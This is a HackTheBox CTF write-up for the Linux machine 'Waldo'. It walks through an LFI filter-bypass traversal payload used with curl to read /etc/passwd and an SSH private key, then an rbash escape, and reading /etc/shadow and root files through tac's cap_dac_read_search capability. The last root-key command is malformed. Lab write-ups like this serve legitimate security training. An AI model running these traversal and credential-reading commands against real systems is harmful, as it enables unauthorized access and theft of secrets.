---
title: "Waldo HackTheBox Writeup: LFI, Container Escape and rbash Bypass"
description: >-
  Waldo HackTheBox Medium Linux machine writeup covering LFI (Local File
  Inclusion) - Filter Bypass, Obtaining a user's SSH private key through the
  LFI, Escaping from a container, Restricted Shell Bypas
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - waldo
  - lfi-local-file-inclusion-filter-bypass
  - escaping-from-a-container
  - restricted-shell-bypass
  - penetration-testing
  - privilege-escalation
---

# Waldo

{% embed url="https://app.hackthebox.com/machines/Waldo" %}

{% hint style="warning" %}
**Skills:**

* LFI (Local File Inclusion) - Filter Bypass
* Obtaining a user's SSH private key through the LFI
* Escaping from a container
* Restricted Shell Bypass
* Abusing Capabilities (cap\_dac\_read\_search+ei) (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2836).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2837).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.87 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2838).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap 22,80:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.10.87 -oN targeted 
```

<figure><img src="../../../.gitbook/assets/image (2839).png" alt=""><figcaption></figcaption></figure>

## Port 80 Exploitation

<figure><img src="../../../.gitbook/assets/image (2840).png" alt=""><figcaption></figcaption></figure>

#### Interception with Burp Suite

We analyze queries and identify a vulnerability **LFI** (Local File Inclusion).

<figure><img src="../../../.gitbook/assets/image (2841).png" alt=""><figcaption></figcaption></figure>

### Test LFI basique

We try to access `/etc/passwd`:

```
../../../../etc/passwd
```

This does not work.

<figure><img src="../../../.gitbook/assets/image (2842).png" alt=""><figcaption></figcaption></figure>

### LFI Filter Bypass

We are testing a bypass with

```
....//....//../....//..//....//etc/passwd
```

This bypass works, and we can now list the `/etc/passwd` file.

<figure><img src="../../../.gitbook/assets/image (2843).png" alt=""><figcaption></figcaption></figure>

#### File extraction with Curl

We use `curl` to recover the file via the vulnerable endpoint:

{% code overflow="wrap" %}
```bash
curl -s -X POST http://10.10.10.87/fileRead.php -d "file=....//....//../....//..//....//etc/passwd" | jq -r '.file'
```
{% endcode %}

We find the user **nobody**.

<figure><img src="../../../.gitbook/assets/image (2844).png" alt=""><figcaption></figcaption></figure>

### Access to the `.ssh` directory of nobody

We intercept the request from the `list.html` page and note that the `path` variable is used to recover files.

<figure><img src="../../../.gitbook/assets/image (2845).png" alt=""><figcaption></figcaption></figure>

We explore the home directory of `nobody`:

```
....//....//../....//..//....//home/nobody/.ssh/
```

<figure><img src="../../../.gitbook/assets/image (2846).png" alt=""><figcaption></figcaption></figure>

We find a `.monitor` file.

#### Extraction of SSH private key

{% code overflow="wrap" %}
```bash
curl -s -X POST http://10.10.10.87/fileRead.php -d "file=....//....//../....//..//....//home/nobody/.ssh/.monitor" | jq -r '.file'
```
{% endcode %}

We're picking up a private key.

<figure><img src="../../../.gitbook/assets/image (2847).png" alt=""><figcaption></figcaption></figure>

#### SSH connection to nobody

We connect with the recovered key:

```bash
ssh nobody@10.10.10.87 -i id_rsa
```

<figure><img src="../../../.gitbook/assets/image (2848).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2849).png" alt="" width="499"><figcaption></figcaption></figure>

## Pivoting User operator

We identify a user `operator`

<figure><img src="../../../.gitbook/assets/image (2850).png" alt=""><figcaption></figcaption></figure>

We find a `authorized_keys` file belonging to `monitor`.

<figure><img src="../../../.gitbook/assets/image (2851).png" alt=""><figcaption></figcaption></figure>

#### SSH connection to monitor

```bash
ssh monitor@127.0.0.1 -i .monitor
```

We find ourselves in a small shell (`rbash`).

<figure><img src="../../../.gitbook/assets/image (2852).png" alt=""><figcaption></figcaption></figure>

### Restricted Shell Bypass

We start a SSH session by specifying `bash`:

```bash
ssh monitor@127.0.0.1 -i .monitor "bash --noprofile"
```

<figure><img src="../../../.gitbook/assets/image (2853).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### Capabilities- Tac

We list files with specific capabilities:

```bash
getcap -r / 2>/dev/null
```

We identify that **tac** has the `cap_dac_read_search+ei` capability:

<figure><img src="../../../.gitbook/assets/image (2854).png" alt=""><figcaption></figcaption></figure>

#### Tap operation to read protected files

The `tac` command (inverse of `cat`) allows us to play the files by inverting their content.

```bash
tac /etc/shadow
```

<figure><img src="../../../.gitbook/assets/image (2855).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

**root.txt Flag Read**

```bash
tac /root/root.txt | tac
```

<figure><img src="../../../.gitbook/assets/image (2857).png" alt="" width="545"><figcaption></figcaption></figure>

**Recovery of SSH root key**

```bash
/usr/bin/tac | /root/.ssh/id_rsa | /usr/bin/tac
```

<figure><img src="../../../.gitbook/assets/image (2856).png" alt="" width="399"><figcaption></figcaption></figure>
